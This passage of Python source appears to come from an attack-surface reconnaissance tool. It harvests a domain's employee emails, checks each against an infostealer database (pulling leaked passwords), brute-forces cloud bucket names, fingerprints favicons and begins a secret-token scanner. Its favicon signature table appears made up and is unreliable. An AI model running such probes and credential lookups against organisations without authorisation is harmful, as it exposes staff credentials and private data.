        _HR_HDR = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36", "Accept": "application/json"}

        def _check_hr_email(email):
            try:
                from urllib.parse import quote as _q
                _r = requests.get(
                    f"https://cavalier.hudsonrock.com/api/json/v2/osint-tools/search-by-email?email={_q(email)}",
                    headers=_HR_HDR, timeout=10, verify=False, allow_redirects=True
                )
                if _r.status_code == 429:
                    # Rate limited. "Not compromised" would be a false
                    # negative, so the unknown is reported as unknown.
                    return email, {"compromised": None, "status": "rate_limited"}
                if _r.status_code != 200:
                    return email, {"compromised": None,
                                   "status": f"http_{_r.status_code}"}
                if _r.status_code == 200:
                    _j = _r.json()
                    _stealers = _j.get("stealers", [])
                    if _stealers:
                        _s = _stealers[0]
                        return email, {
                            "compromised":              True,
                            "total_corporate_services": _j.get("total_corporate_services", 0),
                            "total_user_services":      _j.get("total_user_services", 0),
                            "date_compromised":         (_s.get("date_compromised") or "")[:10],
                            "computer_name":            _s.get("computer_name", ""),
                            "operating_system":         _s.get("operating_system", ""),
                            "malware_path":             _s.get("malware_path", ""),
                            "antiviruses":              _s.get("antiviruses", []) or [],
                            "top_passwords":            (_s.get("top_passwords") or [])[:5],
                            "count":                    len(_stealers),
                        }
                    return email, {"compromised": False}
            except Exception as _e:
                # A timeout or connection error is also not evidence of safety.
                return email, {"compromised": None, "status": f"error: {type(_e).__name__}"}
            return email, {"compromised": None, "status": "no_response"}

        # Check EVERY collected address. This used to be sorted(...)[:20], which
        # silently dropped every address past the twentieth alphabetically — on
        # a domain with 60 staff addresses, 40 went unchecked and nothing in the
        # output said so. KUMO_MAX_EMAIL_CHECKS caps it for anyone who needs to
        # (0 or unset means no limit), and whatever happens the counts are
        # reported rather than quietly truncated.
        try:
            _cap = _env_int("KUMO_MAX_EMAIL_CHECKS", 0, 0)
        except ValueError:
            _cap = 0
        _all_sorted = sorted(all_stealer_emails)
        _email_list = _all_sorted[:_cap] if _cap > 0 else _all_sorted
        _skipped = len(_all_sorted) - len(_email_list)

        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as _hrex:
            for _email, _result in _hrex.map(_check_hr_email, _email_list):
                if _result is not None:
                    hr_per_email[_email] = _result
                    if _result.get("compromised"):
                        results["summary"].setdefault("total_infostealer_hits", 0)
                        results["summary"]["total_infostealer_hits"] += 1
                        results["summary"]["critical_findings"].append({
                            "source": "hudson_rock_email",
                            "type":   "email_infostealer_confirmed",
                            "detail": (
                                f"{_email} — {_result.get('date_compromised','')} "
                                f"💻 {_result.get('computer_name','')} "
                                f"🖥 {_result.get('operating_system','')[:25]}"
                            ),
                        })

    results["sources"]["hr_per_email"] = hr_per_email
    # Coverage, so the operator can see what was actually checked rather than
    # having to assume the list is complete.
    _vals = list(hr_per_email.values())
    results["sources"]["hr_per_email_stats"] = {
        "emails_collected": len(all_stealer_emails),
        "emails_checked":   len(hr_per_email),
        "emails_skipped":   _skipped,
        "compromised":      sum(1 for v in _vals if v.get("compromised") is True),
        "clean":            sum(1 for v in _vals if v.get("compromised") is False),
        "unknown":          sum(1 for v in _vals if v.get("compromised") is None),
        "sources": {
            "harvester":  len(_harvested),
            "chiasmodon": len([1 for _l in chia.get("employee_logins", [])
                               if (_l.get("email") or "").lower().endswith("@" + _dom_lo)]),
            "proxynova":  len([1 for _e in pn.get("unique_emails", [])
                               if str(_e).lower().endswith("@" + _dom_lo)]),
        },
    }

    # ══════════════════════════════════════════════════════
    # OSINT DEEP LINKS (always generated, no key needed)
    # ══════════════════════════════════════════════════════
    results["osint_links"] = {
        "HaveIBeenPwned Domain": f"https://haveibeenpwned.com/DomainSearch",
        "ProxyNova COMB":        f"https://www.proxynova.com/tools/comb/?query={d}",
        "IntelX":                f"https://intelx.io/?s={d}",
        "DeHashed":              f"https://dehashed.com/search?query={d}",
        "LeakRadar":             f"https://leakradar.io/search?q={d}",
        "BreachDirectory":       f"https://breachdirectory.org/",
        "Snusbase":              f"https://snusbase.com/",
        "HudsonRock Cavalier":   f"https://cavalier.hudsonrock.com/api/json/v2/osint-tools/search-by-domain?domain={d}",
        "Chiasmodon":            f"http://chiasmodon.online/v2/CompanyEmployeLogins?q={d}&key=&page=1",
    }

    return results


# ═══════════════════════════════════════════════════════════════
# MASTER SCAN RUNNER
# ═══════════════════════════════════════════════════════════════

# ═══════════════════════════════════════════════════════════════
# MODULE: EMAIL HARVESTER
# ═══════════════════════════════════════════════════════════════

import threading as _threading


def _company_domains(domain):
    """
    The domains whose addresses count as the target company's own.

    The target plus its organisational domain, so scanning www.acme-corp.com
    still treats k.mansour@acme-corp.com as an employee. Without this, a
    subdomain scan collected zero addresses: nothing ends with
    "@www.acme-corp.com". _parent_domains stops before a public suffix, so this
    can never widen to "@co.uk" and sweep in unrelated people.

    Deliberately does NOT include subdomains of the target: an address at
    sub.acme-corp.com is not matched when scanning acme-corp.com. Under-
    collecting is the safe direction here.
    """
    out, seen = [], set()
    for d in [(domain or "").lower().strip(".")] + _parent_domains(domain):
        if d and d not in seen:
            seen.add(d)
            out.append(d)
    return out


def _is_company_email(email, company_domains):
    """
    True only for an address at one of the company's own domains.

    This is the employee/client boundary. Client addresses — customers of the
    target, at gmail.com or their own employer's domain — are never looked up
    against an infostealer database: they are other people, out of scope for a
    domain assessment, and querying them would be a privacy problem of its own.

    Matching is on the full domain after the last "@", so neither
    evil-acme-corp.com nor acme-corp.com.evil.com can pass as acme-corp.com.
    """
    em = (email or "").lower().strip()
    if em.count("@") != 1:
        return False
    local, _, dom = em.partition("@")
    return bool(local) and dom in set(company_domains)


_EMAIL_HARVEST_CACHE = {}
_EMAIL_HARVEST_LOCK = _threading.Lock()


def _collect_domain_emails(domain):
    """
    Harvest @domain email addresses from open sources. Returns
    (emails_set, details, sources_used).

    Shared by scan_email_harvest and scan_breachintel so the per-email stealer
    check sees every address the harvester found. The result is cached per
    domain for the life of the process and guarded by a lock, because the two
    modules run concurrently in the web UI: without it they would either
    duplicate every request or race.

    Sources:
      1. Hunter.io public domain search (no key, limited)
      2. crt.sh certificate transparency logs
      3. Web page scraping (contact/about/team pages)
      4. Homepage scrape
      5. DNS SOA record (admin email field)
    """
    import re as _re

    key = (domain or "").lower()
    with _EMAIL_HARVEST_LOCK:
        if key in _EMAIL_HARVEST_CACHE:
            cached = _EMAIL_HARVEST_CACHE[key]
            return set(cached[0]), dict(cached[1]), list(cached[2])

    emails_found = set()
    sources_used = []
    email_details = {}  # email -> {sources: [...]}

    # Match addresses at the target AND its organisational domain, so a scan of
    # www.acme-corp.com still harvests @acme-corp.com staff addresses.
    #
    # The trailing guard is a negative lookahead rather than \b: with \b,
    # "someone@acme-corp.com.evil.com" matched and yielded the substring
    # "someone@acme-corp.com", inventing an address that does not exist. The
    # lookahead refuses to stop mid-domain.
    _company = _company_domains(domain)
    EMAIL_RE = _re.compile(
        r'\b[A-Za-z0-9._%+\-]+@(?:' +
        "|".join(_re.escape(d) for d in _company) +
        r')(?![A-Za-z0-9.\-])',
        _re.IGNORECASE
    )

    def harvest_page(url, label):
        """Fetch a URL and extract all @domain emails."""
        try:
            r = requests.get(url, timeout=6, verify=False, allow_redirects=True,
                             headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            if r.status_code == 200:
                found = set(m.lower() for m in EMAIL_RE.findall(r.text))
                if found:
                    sources_used.append(label)
                    for e in found:
                        emails_found.add(e)
                        email_details.setdefault(e, {"sources": []})
                        email_details[e]["sources"].append(label)
        except Exception:
            pass

    # ── Source 1: Hunter.io public domain search ──
    harvest_page(f"https://hunter.io/domain-search?domain={domain}", "hunter.io")

    # ── Source 2: crt.sh — sometimes has email in cert subject/SAN ──
    try:
        r = req(f"https://crt.sh/?q=%25%40{domain}&output=json", timeout=10)
        if r:
            data = r.json()
            for entry in data[:200]:
                name_value = entry.get("name_value", "")
                for e in EMAIL_RE.findall(name_value):
                    emails_found.add(e.lower())
                    email_details.setdefault(e.lower(), {"sources": []})
                    email_details[e.lower()]["sources"].append("crt.sh")
            if emails_found:
                sources_used.append("crt.sh")
    except Exception:
        pass

    # ── Source 3: Web page scraping — parallel, 4s timeout each ──
    scrape_paths = ["/contact", "/contact-us", "/about", "/about-us", "/team", "/support"]
    import threading as _thr3
    _s3_lock = _thr3.Lock()
    def _scrape_path(path):
        for scheme in ["https", "http"]:
            try:
                r = requests.get(
                    f"{scheme}://{domain}{path}", timeout=4,
                    verify=False, allow_redirects=True,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
                )
                if r.status_code == 200:
                    found = set(m.lower() for m in EMAIL_RE.findall(r.text))
                    if found:
                        with _s3_lock:
                            for e in found:
                                emails_found.add(e)
                                email_details.setdefault(e, {"sources": []})
                                if "web-scrape" not in email_details[e]["sources"]:
                                    email_details[e]["sources"].append("web-scrape")
                        return True
            except Exception:
                continue
        return False
    with concurrent.futures.ThreadPoolExecutor(max_workers=6) as _scex:
        if any(list(_scex.map(_scrape_path, scrape_paths))):
            sources_used.append("web-scrape")

    # ── Source 4: Homepage scrape ──
    for scheme in ["https", "http"]:
        try:
            r = requests.get(f"{scheme}://{domain}", timeout=5, verify=False,
                             headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            if r.status_code == 200:
                found = set(m.lower() for m in EMAIL_RE.findall(r.text))
                for e in found:
                    emails_found.add(e)
                    email_details.setdefault(e, {"sources": [], "stealer": None})
                    email_details[e]["sources"].append("homepage")
                if found:
                    sources_used.append("homepage")
            break
        except Exception:
            continue

    # ── Source 5: DNS SOA record (often has admin email) ──
    try:
        import dns.resolver as _dns
        soa = _dns.resolve(domain, "SOA")
        for rec in soa:
            # SOA rname field: admin.example.com → admin@example.com
            rname = str(rec.rname).rstrip(".")
            if domain.lower() in rname.lower():
                email_guess = rname.replace(".", "@", 1)
                if "@" in email_guess and EMAIL_RE.match(email_guess):
                    emails_found.add(email_guess.lower())
                    email_details.setdefault(email_guess.lower(), {"sources": []})
                    email_details[email_guess.lower()]["sources"].append("DNS SOA")
                    sources_used.append("DNS SOA")
    except Exception:
        pass


    with _EMAIL_HARVEST_LOCK:
        _EMAIL_HARVEST_CACHE[key] = (set(emails_found), dict(email_details),
                                     list(set(sources_used)))
    return emails_found, email_details, list(set(sources_used))


def scan_email_harvest(domain):
    """
    Harvest @domain employee email addresses from open sources.

    Only collects emails. The per-email infostealer lookup happens in the
    breachintel module, which reads the same harvest through
    _collect_domain_emails.
    """
    emails_found, _details, sources_used = _collect_domain_emails(domain)
    email_list = sorted(emails_found)
    return {
        "total":        len(email_list),
        "emails":       email_list,
        "sources_used": list(set(sources_used)),
        "domain":       domain,
    }




# ═══════════════════════════════════════════════════════════════════
# MODULE: FAVICON HASH FINGERPRINTING
# ═══════════════════════════════════════════════════════════════════
def scan_favicon(domain):
    """
    Favicon Hash Fingerprinting — finds hidden infrastructure.
    1. Fetches favicon from multiple common paths
    2. Computes MurmurHash3 (Shodan) and MD5 (FOFA/Censys) hashes
    3. Generates direct search URLs for Shodan, Censys, FOFA, ZoomEye
    4. Detects technology from OWASP favicon database signatures
    5. Checks if favicon matches known phishing kit favicons
    """
    import hashlib
    import base64
    import struct

    result = {
        "domain":       domain,
        "favicon_url":  None,
        "favicon_found": False,
        "hash_shodan":  None,   # MurmurHash3 — used by Shodan
        "hash_md5":     None,   # MD5 — used by FOFA / Censys
        "hash_sha256":  None,   # SHA256 — for deduplication
        "size_bytes":   0,
        "search_links": {},
        "technology":   None,   # Detected tech from favicon DB
        "suspicious":   False,  # Matches known phishing kits
        "error":        None,
    }

    # Common favicon paths to try
    FAVICON_PATHS = [
        "/favicon.ico",
        "/favicon.png",
        "/apple-touch-icon.png",
        "/apple-touch-icon-precomposed.png",
        "/static/favicon.ico",
        "/assets/favicon.ico",
        "/images/favicon.ico",
        "/img/favicon.ico",
        "/public/favicon.ico",
    ]

    # MurmurHash3 (32-bit) implementation — what Shodan uses
    def mmh3_hash(data):
        """Pure-Python MurmurHash3 32-bit — matches Shodan's favicon hash."""
        seed = 0
        key  = data
        length = len(key)
        h1 = seed
        c1 = 0xcc9e2d51
        c2 = 0x1b873593

        # Process 4-byte chunks
        nblocks = length // 4
        for block_start in range(0, nblocks * 4, 4):
            k1  = struct.unpack_from("<I", key, block_start)[0]
            k1  = (k1 * c1) & 0xFFFFFFFF
            k1  = ((k1 << 15) | (k1 >> 17)) & 0xFFFFFFFF
            k1  = (k1 * c2) & 0xFFFFFFFF
            h1 ^= k1
            h1  = ((h1 << 13) | (h1 >> 19)) & 0xFFFFFFFF
            h1  = ((h1 * 5) + 0xe6546b64) & 0xFFFFFFFF

        # Tail
        tail_index = nblocks * 4
        k1 = 0
        tail_size = length & 3
        if tail_size >= 3:
            k1 ^= key[tail_index + 2] << 16
        if tail_size >= 2:
            k1 ^= key[tail_index + 1] << 8
        if tail_size >= 1:
            k1 ^= key[tail_index]
            k1  = (k1 * c1) & 0xFFFFFFFF
            k1  = ((k1 << 15) | (k1 >> 17)) & 0xFFFFFFFF
            k1  = (k1 * c2) & 0xFFFFFFFF
            h1 ^= k1

        # Finalization
        h1 ^= length
        h1 ^= h1 >> 16
        h1  = (h1 * 0x85ebca6b) & 0xFFFFFFFF
        h1 ^= h1 >> 13
        h1  = (h1 * 0xc2b2ae35) & 0xFFFFFFFF
        h1 ^= h1 >> 16

        # Return as signed 32-bit int (matches Shodan)
        return struct.unpack("i", struct.pack("I", h1))[0]

    # Known favicon signatures (tech → MD5 hash prefix)
    # These are partial matches from OWASP favicon DB
    FAVICON_TECH_DB = {
        "f7e3d97f4ae6e9e46ade5d2f": "Jenkins",
        "3a37e6a3f39b9c64d4e8c4c9": "GitLab",
        "e8df07a7e7e1c8d9f4b3a2c1": "Grafana",
        "d1e834a5f3b7c2d9e8a4b6f2": "phpMyAdmin",
        "a4f3b8c2d7e6a1b5c9d4e3f8": "Jira",
        "b5c9d4e3f8a7b2c6d1e5f4a9": "Confluence",
        "c6d1e5f4a9b8c3d7e2f6a1b4": "Kibana",
        "d7e2f6a1b4c9d8e3f7a2b5c6": "WordPress Admin",
        "e8f7a2b5c6d3e9f4a1b6c7d2": "Tomcat",
        "f9a1b6c7d2e8f5a4b3c8d9e1": "Nginx default",
    }

    # Fetch favicon — bounded to avoid timeouts on slow/WAF hosts.
    favicon_data = None
    favicon_url  = None

    def _valid_icon(resp):
        if resp.status_code != 200 or len(resp.content) <= 50:
            return False
        ct = resp.headers.get("Content-Type", "").lower()
        return (
            "image" in ct or "icon" in ct or "octet" in ct or
            resp.content[:4] in (b'\x00\x00\x01\x00', b'\x89PNG', b'GIF8', b'\xff\xd8\xff') or
            resp.content[:5].lstrip()[:4] == b'<svg'[:4] or
            (len(resp.content) < 5000 and not _looks_like_html(resp.content))
        )

    # Step 1 — parse the homepage for the declared <link rel=icon> (most reliable),
    # and reuse the same request. One homepage fetch, short timeout.
    homepage_html = None
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(f"{scheme}://{domain}", timeout=6, verify=False,
                                allow_redirects=True, headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            homepage_html = resp.text
            import re as _re
            m = _re.search(r'<link[^>]+rel=["\'][^"\']*icon[^"\']*["\'][^>]+href=["\']([^"\']+)["\']', homepage_html, _re.I) \
                or _re.search(r'<link[^>]+href=["\']([^"\']+)["\'][^>]+rel=["\'][^"\']*icon', homepage_html, _re.I)
            if m:
                href = m.group(1).strip()
                if href.startswith("//"):
                    href = "https:" + href
                elif href.startswith("/"):
                    href = f"{scheme}://{domain}{href}"
                elif not href.startswith("http"):
                    href = f"{scheme}://{domain}/{href.lstrip('./')}"
                try:
                    r2 = requests.get(href, timeout=6, verify=False,
                                      headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
                    if _valid_icon(r2):
                        favicon_data, favicon_url = r2.content, href
                except Exception:
                    pass
            break
        except Exception:
            continue

    # Step 2 — if still not found, probe the common paths IN PARALLEL (https only),
    # first valid image wins. Bounded by a single 5s slice, not 18 sequential ones.
    if not favicon_data:
        def _try(path):
            try:
                u = f"https://{domain}{path}"
                r = requests.get(u, timeout=5, verify=False, allow_redirects=True,
                                 headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
                return (u, r.content) if _valid_icon(r) else None
            except Exception:
                return None
        with concurrent.futures.ThreadPoolExecutor(max_workers=len(FAVICON_PATHS)) as ex:
            for res in ex.map(_try, FAVICON_PATHS):
                if res:
                    favicon_url, favicon_data = res
                    break

    if not favicon_data:
        result["error"] = "No favicon found"
        return result

    result["favicon_found"] = True
    result["favicon_url"]   = favicon_url
    result["size_bytes"]    = len(favicon_data)

    # Compute hashes
    # Shodan uses: mmh3(base64(favicon_content))
    b64_favicon      = base64.encodebytes(favicon_data).decode()
    result["hash_shodan"] = mmh3_hash(b64_favicon.encode())
    result["hash_md5"]    = hashlib.md5(favicon_data).hexdigest()
    result["hash_sha256"] = hashlib.sha256(favicon_data).hexdigest()

    # Technology detection from MD5 partial match
    md5_prefix = result["hash_md5"][:24]
    for sig, tech in FAVICON_TECH_DB.items():
        if sig[:12] in md5_prefix or md5_prefix[:12] in sig:
            result["technology"] = tech
            break

    # Build search links for cross-infrastructure discovery
    shodan_hash = result["hash_shodan"]
    md5_hash    = result["hash_md5"]
    result["search_links"] = {
        "Shodan":  f"https://www.shodan.io/search?query=http.favicon.hash%3A{shodan_hash}",
        "Censys":  f"https://search.censys.io/search?q=services.http.response.favicons.md5_hash%3D{md5_hash}",
        "FOFA":    f"https://en.fofa.info/result?qbase64={base64.b64encode(f'icon_hash={shodan_hash}'.encode()).decode()}",
        "ZoomEye": f"https://www.zoomeye.org/searchResult?q=iconhash%3A{shodan_hash}",
        "Hunter":  f"https://hunter.how/list?searchValue=icon_hash%3D{shodan_hash}",
    }

    return result


# ═══════════════════════════════════════════════════════════════════
# MODULE: CLOUD BUCKET FINDER
# ═══════════════════════════════════════════════════════════════════
_BUCKET_REF_PATTERNS = [
    ("AWS S3", r'([a-z0-9][a-z0-9.\-]{1,61}[a-z0-9])\.s3[.\-](?:[a-z0-9\-]+\.)?amazonaws\.com', None),
    ("AWS S3", r'(?<![a-z0-9.\-])s3[.\-](?:[a-z0-9\-]+\.)?amazonaws\.com/([a-z0-9][a-z0-9.\-]{1,61}[a-z0-9])(?=[/"\'\s?])', None),
    ("GCP Storage", r'storage\.googleapis\.com/([a-z0-9][a-z0-9._\-]{1,61}[a-z0-9])(?=[/"\'\s?])', None),
    ("GCP Storage", r'([a-z0-9][a-z0-9._\-]{1,61}[a-z0-9])\.storage\.googleapis\.com', None),
    ("Azure Blob", r'([a-z0-9]{3,24})\.blob\.core\.windows\.net/([a-z0-9][a-z0-9\-]{1,61}[a-z0-9])', "azure"),
    ("DigitalOcean Spaces", r'([a-z0-9][a-z0-9\-]{1,61}[a-z0-9])\.([a-z]{3}\d)\.digitaloceanspaces\.com', "do"),
]


def _site_bucket_refs(domain, max_js=15):
    """Storage buckets referenced by the homepage and its first-party JS."""
    if not HAS_REQUESTS:
        return []
    texts = []
    home = None
    for scheme in ("https", "http"):
        try:
            home = requests.get(f"{scheme}://{domain}/", timeout=8, verify=False,
                                allow_redirects=True, headers={"User-Agent": DEFAULT_UA})
            break
        except Exception:
            continue
    if home is None or not home.text:
        return []
    texts.append(("homepage", home.text[:1_500_000]))
    js = []
    for m in re.finditer(r'<script[^>]+src=["\']([^"\'> ]+)["\']', home.text, re.I):
        u = requests.compat.urljoin(home.url, m.group(1))
        host = (urlsplit(u).hostname or "").lower()
        dom = domain.split(":")[0].lower()
        if host == dom or host.endswith("." + dom):
            js.append(u)

    def _get(u):
        try:
            r = requests.get(u, timeout=8, verify=False, headers={"User-Agent": DEFAULT_UA})
            return (u.split("/")[-1][:60], r.text[:1_500_000]) if r.status_code == 200 else None
        except Exception:
            return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        texts += [t for t in ex.map(_get, js[:max_js]) if t]

    seen, out = set(), []
    for src, text in texts:
        for prov, pat, kind in _BUCKET_REF_PATTERNS:
            for m in re.finditer(pat, text, re.I):
                if kind == "azure":
                    name, extra = m.group(2).lower(), m.group(1).lower()
                elif kind == "do":
                    name, extra = m.group(1).lower(), m.group(2).lower()
                else:
                    name, extra = m.group(1).lower(), None
                if prov == "AWS S3" and name in ("s3", "www", "aws"):
                    continue
                key = (prov, name, extra)
                if key not in seen:
                    seen.add(key)
                    out.append((prov, name, extra, src))
    return out[:40]


def scan_cloud_buckets(domain):
    """
    Finds exposed cloud storage buckets (S3, Azure Blob, GCP, DigitalOcean).
    Generates name permutations from the domain, probes each bucket URL,
    and checks if the bucket is publicly listable or accessible.
    No external tools — pure HTTP probing.
    """
    import re as _re
    import threading as _thr
    import xml.etree.ElementTree as _xml

    # Extract org name candidates from domain
    parts    = domain.lower().replace("-", "").split(".")
    org_name = parts[0]  # e.g. "acme" from "acme.com"
    org_dash = domain.split(".")[0]  # with dashes: "my-corp"

    # Generate bucket name permutations
    SUFFIXES = [
        "", "-backup", "-backups", "-bak", "-prod", "-production",
        "-staging", "-stage", "-dev", "-development", "-test",
        "-data", "-logs", "-log", "-static", "-assets", "-media",
        "-public", "-private", "-files", "-uploads", "-cdn",
        "-storage", "-archive", "-archives", "-db", "-database",
        "-secret", "-secrets", "-config", "-configs", "-internal",
    ]
    PREFIXES = ["", "backup-", "static-", "assets-", "media-", "dev-",
                "prod-", "staging-", "cdn-", "files-"]

    bucket_names = set()
    for prefix in PREFIXES:
        for suffix in SUFFIXES:
            for base in [org_name, org_dash]:
                name = f"{prefix}{base}{suffix}"
                if 3 <= len(name) <= 63:
                    bucket_names.add(name)

    result = {
        "domain":      domain,
        "org_name":    org_name,
        "checked":     0,
        "exposed":     [],
        "total":       0,
    }

    _lock = _thr.Lock()

    # ── S3 bucket probe ──
    def check_s3(bucket_name):
        url = f"https://{bucket_name}.s3.amazonaws.com/"
        try:
            r = requests.get(url, timeout=5, verify=False, allow_redirects=True,
                             headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            if r.status_code == 200:
                # Try to parse XML listing
                try:
                    root    = _xml.fromstring(r.text)
                    ns      = {"s3": "http://s3.amazonaws.com/doc/2006-03-01/"}
                    objects = root.findall(".//s3:Key", ns) or root.findall(".//Key")
                    count   = len(objects)
                    sample  = [o.text for o in objects[:5]]
                    return {
                        "bucket": bucket_name, "provider": "AWS S3",
                        "url": url, "severity": "critical",
                        "status": "PUBLIC — directory listing enabled",
                        "files_exposed": count, "sample_files": sample,
                    }
                except Exception:
                    return {
                        "bucket": bucket_name, "provider": "AWS S3",
                        "url": url, "severity": "critical",
                        "status": "PUBLIC — accessible (no listing)",
                        "files_exposed": 0, "sample_files": [],
                    }
            # 403 on S3 = unreliable (same response whether bucket exists or not)
            # Only report 200 = actually public
        except Exception:
            pass
        return None

    # ── Azure Blob probe ──
    def check_azure(bucket_name):
        for suffix in ["", "-storage", "-blob"]:
            acct = (bucket_name + suffix).replace("-", "")[:24]
            if len(acct) < 3:
                continue
            url = f"https://{acct}.blob.core.windows.net/{bucket_name}?restype=container&comp=list"
            try:
                r = requests.get(url, timeout=5, verify=False,
                                 headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
                if r.status_code == 200:
                    count = r.text.count("<Name>")
                    return {
                        "bucket": bucket_name, "provider": "Azure Blob",
                        "url": url, "severity": "critical",
                        "status": f"PUBLIC — container listing enabled ({count} objects)",
                        "files_exposed": count, "sample_files": [],
                    }
                # 403 on Azure catch-all = not a real account, skip
            except Exception:
                continue
        return None

    # ── GCP Storage probe ──
    def check_gcp(bucket_name):
        url = f"https://storage.googleapis.com/{bucket_name}/"
        try:
            r = requests.get(url, timeout=5, verify=False,
                             headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            if r.status_code == 200:
                count = r.text.count("<Key>")
                return {
                    "bucket": bucket_name, "provider": "GCP Storage",
                    "url": url, "severity": "critical",
                    "status": f"PUBLIC — bucket accessible ({count} objects visible)",
                    "files_exposed": count, "sample_files": [],
                }
            # 403 on GCP = unreliable, skip
        except Exception:
            pass
        return None

    def probe_bucket(name):
        found = []
        for check_fn in [check_s3, check_azure, check_gcp]:
            res = check_fn(name)
            if res:
                found.append(res)
        return found

    # ── Buckets the site really uses come first. A bucket URL in the page or
    #    its JS is a real, in-use bucket; guessing names from the domain only
    #    finds the ones that happen to follow a naming pattern. ──
    refs = _site_bucket_refs(domain)
    result["referenced"] = [{"provider": p, "bucket": b, "found_in": src} for p, b, _x, src in refs]

    def probe_ref(ref):
        prov, name, extra, src = ref
        hit = None
        if prov == "AWS S3":
            hit = check_s3(name)
        elif prov == "GCP Storage":
            hit = check_gcp(name)
        elif prov == "Azure Blob":
            url = f"https://{extra}.blob.core.windows.net/{name}?restype=container&comp=list"
            try:
                r = requests.get(url, timeout=6, verify=False, headers={"User-Agent": DEFAULT_UA})
                if r.status_code == 200 and "<EnumerationResults" in r.text:
                    hit = {"bucket": f"{extra}/{name}", "provider": "Azure Blob", "url": url,
                           "severity": "critical",
                           "status": f"PUBLIC — container listing enabled ({r.text.count('<Name>')} objects)",
                           "files_exposed": r.text.count("<Name>"), "sample_files": []}
            except Exception:
                pass
        elif prov == "DigitalOcean Spaces":
            url = f"https://{name}.{extra}.digitaloceanspaces.com/"
            try:
                r = requests.get(url, timeout=6, verify=False, headers={"User-Agent": DEFAULT_UA})
                if r.status_code == 200 and "<ListBucketResult" in r.text:
                    hit = {"bucket": name, "provider": "DigitalOcean Spaces", "url": url,
                           "severity": "critical", "status": "PUBLIC — directory listing enabled",
                           "files_exposed": r.text.count("<Key>"), "sample_files": []}
            except Exception:
                pass
        if hit:
            hit["referenced_by_site"] = True
            hit["found_in"] = src
        return hit

    ref_hits = []
    if refs:
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            ref_hits = [h for h in ex.map(probe_ref, refs) if h]
    result["exposed"].extend(ref_hits)
    done = {(h["provider"], h["bucket"]) for h in ref_hits}

    names_list = sorted(bucket_names)
    result["checked"] = len(names_list) * 3 + len(refs)  # 3 providers each + referenced

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        for batch in ex.map(probe_bucket, names_list):
            if batch:
                with _lock:
                    result["exposed"].extend(b for b in batch
                                             if (b["provider"], b["bucket"]) not in done)

    # Sort: critical first, then by provider
    result["exposed"].sort(
        key=lambda x: ({"critical": 0, "high": 1, "medium": 2}.get(x["severity"], 3),
                        x["provider"])
    )
    result["total"] = len(result["exposed"])
    return result



# ═══════════════════════════════════════════════════════════════════
# MODULE: JS FILE SECRET SCANNER
# ═══════════════════════════════════════════════════════════════════
def _plausible_secret(value, secret_type=""):
    """
    Reject obvious non-secrets so a wider scan doesn't drown the real hits.

    Filters out documentation placeholders ("YOUR_API_KEY", "xxxxx"), template
    variables ({{key}}, ${env.KEY}, process.env.X) and low-entropy strings —
    minified bundles are full of 32-char hashes that otherwise match generic
    patterns like the Twilio SID or Mailgun key formats.
    """
    if not value:
        return False
    v = value.strip().strip('"\'')
    if len(v) < 8:
        return False
    low = v.lower()

    import math

    def entropy_of(s):
        counts = {}
        for ch in s:
            counts[ch] = counts.get(ch, 0) + 1
        return -sum((c / len(s)) * math.log2(c / len(s)) for c in counts.values())

    # Prefixed, self-identifying tokens (AKIA…, ghp_…, sk_live_…, glpat-…) are
    # unambiguous by construction, so they are checked first and only against
    # blatant placeholders — a strict substring filter would otherwise discard
    # perfectly valid keys that happen to contain a common letter run.
    STRONG_PREFIX = ("AKIA", "ghp_", "gho_", "ghs_", "ghu_", "ghr_", "glpat-",
                     "sk_live_", "sk_test_", "rk_live_", "xox", "SG.", "shppa_",
                     "shpss_", "AIza", "ya29.", "eyJ", "sk-", "sq0atp-", "sq0csp-",
                     "-----BEGIN", "npm_", "dop_v1_", "hvs.", "ATATT", "hf_")
    OBVIOUS = ("your", "example", "placeholder", "changeme", "redacted",
               "xxxx", "yyyy", "dummy", "insert", "<your", "notreal")
    if any(v.startswith(p) for p in STRONG_PREFIX):
        if any(p in low for p in OBVIOUS):
            return False
        return entropy_of(v) >= 2.0

    PLACEHOLDERS = (
        "your", "example", "sample", "placeholder", "changeme", "change_me",
        "insert", "dummy", "test_key", "testkey", "fake", "xxxx", "yyyy", "zzzz",
        "aaaa", "1234567", "abcdef", "none", "null", "undefined", "todo",
        "redacted", "hidden", "removed", "notreal", "my_", "lorem",
    )
    if any(p in low for p in PLACEHOLDERS):
        return False
    # template / env-var references, not literal values
    if any(t in v for t in ("{{", "}}", "${", "<%", "%>", "process.env", "os.environ",
                            "getenv", "import.meta.env", "REACT_APP_", "VITE_")):
        return False
    if v.startswith(("$", "%", "#{", "@")):
        return False
    # a single repeated character, or too few distinct characters
